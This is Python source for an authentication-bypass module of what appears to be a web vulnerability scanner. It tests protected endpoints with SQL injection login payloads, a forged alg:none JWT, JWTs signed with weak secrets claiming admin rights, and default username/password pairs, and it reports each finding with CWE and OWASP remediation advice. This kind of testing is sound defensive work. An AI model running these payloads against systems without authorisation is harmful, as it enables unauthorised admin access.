"""
Authentication Bypass Scanner Module
"""

from typing import List
import base64
import json
from .scanner_base import BaseScanner, ScanResult, Severity


class AuthBypassScanner(BaseScanner):
    """Scanner for authentication bypass vulnerabilities"""

    def scan(self) -> List[ScanResult]:
        """Run authentication bypass scan"""
        results = []

        # Test protected endpoints
        protected_endpoints = [
            '/admin/',
            '/api/admin/',
            '/dashboard/',
            '/profile/',
            '/settings/',
        ]

        for endpoint in protected_endpoints:
            self.log(f"Testing auth bypass on {endpoint}")

            # Test 1: Direct access without authentication
            result = self._test_direct_access(endpoint)
            if result and result.vulnerable:
                results.append(result)
                continue

            # Test 2: SQL injection in login
            result = self._test_sql_injection_bypass(endpoint)
            if result and result.vulnerable:
                results.append(result)
                continue

            # Test 3: JWT vulnerabilities
            result = self._test_jwt_bypass(endpoint)
            if result and result.vulnerable:
                results.append(result)
                continue

            # Test 4: Session fixation
            result = self._test_session_fixation(endpoint)
            if result and result.vulnerable:
                results.append(result)

        # Test login endpoints specifically
        login_endpoints = ['/login/', '/api/auth/', '/api/login/']

        for endpoint in login_endpoints:
            # Test weak credentials
            result = self._test_weak_credentials(endpoint)
            if result and result.vulnerable:
                results.append(result)

        if not results:
            results.append(self.create_result(
                attack_type='auth_bypass',
                endpoint=self.target_url,
                vulnerable=False,
                severity=Severity.INFO,
                description='No authentication bypass vulnerabilities detected'
            ))

        return results

    def _test_direct_access(self, endpoint: str) -> ScanResult:
        """Test if protected endpoints can be accessed without authentication"""

        # Try accessing without any authentication headers
        response = self.make_request(endpoint)

        if not response:
            return None

        # Check if access was granted (200 OK with substantial content)
        if response.status_code == 200 and len(response.text) > 500:
            # Check for login redirects or authentication errors
            auth_indicators = [
                'login',
                'authenticate',
                'unauthorized',
                'forbidden',
                'access denied'
            ]

            if not self.check_response(response, auth_indicators):
                return self.create_result(
                    attack_type='auth_bypass',
                    endpoint=endpoint,
                    vulnerable=True,
                    severity=Severity.CRITICAL,
                    description=f'Protected endpoint accessible without authentication',
                    payload=f'GET {endpoint} (no auth headers)',
                    evidence=f'Status: {response.status_code}, Content length: {len(response.text)}',
                    recommendation='Implement proper authentication checks on all protected endpoints. Require valid session/token for access.',
                    cwe='CWE-306',
                    owasp='A07:2021 - Identification and Authentication Failures'
                )

        return None

    def _test_sql_injection_bypass(self, endpoint: str) -> ScanResult:
        """Test SQL injection in authentication"""

        # If this looks like a login endpoint or has a login form
        login_payloads = [
            ("admin' OR '1'='1", "anything"),
            ("admin'--", ""),
            ("' OR 1=1--", "' OR 1=1--"),
            ("admin' /*", "*/OR/*", "1='1"),
        ]

        # Try to find login endpoint
        login_endpoint = endpoint.replace('/admin', '/login').replace('/dashboard', '/login')

        for username, password in login_payloads[:3]:
            data = {
                'username': username,
                'password': password
            }

            response = self.make_request(login_endpoint, method='POST', data=data)

            if response:
                # Check if we got redirected to admin/dashboard (successful login)
                if response.status_code in [200, 302, 303]:
                    success_indicators = ['dashboard', 'welcome', 'admin', 'logout']

                    if self.check_response(response, success_indicators):
                        return self.create_result(
                            attack_type='auth_bypass',
                            endpoint=login_endpoint,
                            vulnerable=True,
                            severity=Severity.CRITICAL,
                            description='SQL injection allows authentication bypass',
                            payload=f'username={username}, password={password}',
                            evidence=f'Status: {response.status_code}, Response: {response.text[:200]}',
                            recommendation='Use parameterized queries for all database operations. Never concatenate user input into SQL queries. Implement prepared statements.',
                            cwe='CWE-89',
                            owasp='A03:2021 - Injection'
                        )

        return None

    def _test_jwt_bypass(self, endpoint: str) -> ScanResult:
        """Test JWT authentication vulnerabilities"""

        # Create a fake JWT with alg:none
        header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip('=')
        payload = base64.urlsafe_b64encode(b'{"user":"admin","role":"admin"}').decode().rstrip('=')
        fake_jwt = f'{header}.{payload}.'

        # Try accessing with fake JWT
        response = self.make_request(
            endpoint,
            headers={'Authorization': f'Bearer {fake_jwt}'}
        )

        if response and response.status_code == 200 and len(response.text) > 500:
            # Check if access was granted
            error_indicators = ['invalid', 'unauthorized', 'forbidden', 'token']

            if not self.check_response(response, error_indicators):
                return self.create_result(
                    attack_type='auth_bypass',
                    endpoint=endpoint,
                    vulnerable=True,
                    severity=Severity.CRITICAL,
                    description='JWT authentication bypass via alg:none vulnerability',
                    payload=fake_jwt,
                    evidence=f'Fake JWT accepted, Status: {response.status_code}',
                    recommendation='Never accept JWT tokens with alg:none. Always validate JWT signature with a strong secret. Use well-tested JWT libraries.',
                    cwe='CWE-347',
                    owasp='A07:2021 - Identification and Authentication Failures'
                )

        # Test with weak JWT secret
        try:
            import jwt
            weak_secrets = ['secret', '123456', 'password', 'admin']

            for secret in weak_secrets:
                try:
                    token = jwt.encode(
                        {'user': 'admin', 'role': 'admin'},
                        secret,
                        algorithm='HS256'
                    )

                    response = self.make_request(
                        endpoint,
                        headers={'Authorization': f'Bearer {token}'}
                    )

                    if response and response.status_code == 200:
                        return self.create_result(
                            attack_type='auth_bypass',
                            endpoint=endpoint,
                            vulnerable=True,
                            severity=Severity.HIGH,
                            description='JWT uses weak secret key',
                            payload=f'JWT signed with weak secret: {secret}',
                            evidence=f'Token accepted, Status: {response.status_code}',
                            recommendation='Use strong, randomly generated JWT secrets (minimum 256 bits). Store secrets securely, never hardcode.',
                            cwe='CWE-798',
                            owasp='A07:2021 - Identification and Authentication Failures'
                        )
                except:
                    continue
        except ImportError:
            pass

        return None

    def _test_session_fixation(self, endpoint: str) -> ScanResult:
        """Test for session fixation vulnerabilities"""

        # Get a session cookie
        response1 = self.make_request('/')

        if not response1:
            return None

        # Extract session cookie if present
        set_cookie = response1.headers.get('Set-Cookie', '')

        if 'session' in set_cookie.lower() or 'sid' in set_cookie.lower():
            # Try to reuse the same session cookie after "login"
            cookies = response1.cookies

            # Attempt login with the existing session
            login_data = {'username': 'test', 'password': 'test'}
            response2 = self.make_request('/login/', method='POST', data=login_data, cookies=cookies)

            if response2:
                # Check if session ID changed after login
                new_cookie = response2.headers.get('Set-Cookie', '')

                if not new_cookie or set_cookie == new_cookie:
                    return self.create_result(
                        attack_type='auth_bypass',
                        endpoint='/login/',
                        vulnerable=True,
                        severity=Severity.MEDIUM,
                        description='Session fixation vulnerability: Session ID not regenerated after login',
                        payload='Session cookie reused across authentication boundary',
                        evidence=f'Pre-login cookie: {set_cookie[:100]}',
                        recommendation='Regenerate session ID upon login. Invalidate old sessions after authentication.',
                        cwe='CWE-384',
                        owasp='A07:2021 - Identification and Authentication Failures'
                    )

        return None

    def _test_weak_credentials(self, endpoint: str) -> ScanResult:
        """Test for default/weak credentials"""

        weak_credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('root', 'root'),
            ('administrator', 'administrator'),
        ]

        for username, password in weak_credentials:
            data = {
                'username': username,
                'password': password
            }

            response = self.make_request(endpoint, method='POST', data=data)

            if response and response.status_code in [200, 302, 303]:
                # Check for successful login indicators
                success_indicators = ['dashboard', 'welcome', 'logout', 'success']

                if self.check_response(response, success_indicators):
                    return self.create_result(
                        attack_type='auth_bypass',
                        endpoint=endpoint,
                        vulnerable=True,
                        severity=Severity.CRITICAL,
                        description=f'Default credentials accepted: {username}/{password}',
                        payload=f'username={username}, password={password}',
                        evidence=f'Login successful with default credentials',
                        recommendation='Disable default credentials. Enforce strong password policy. Require password change on first login.',
                        cwe='CWE-798',
                        owasp='A07:2021 - Identification and Authentication Failures'
                    )

        return None
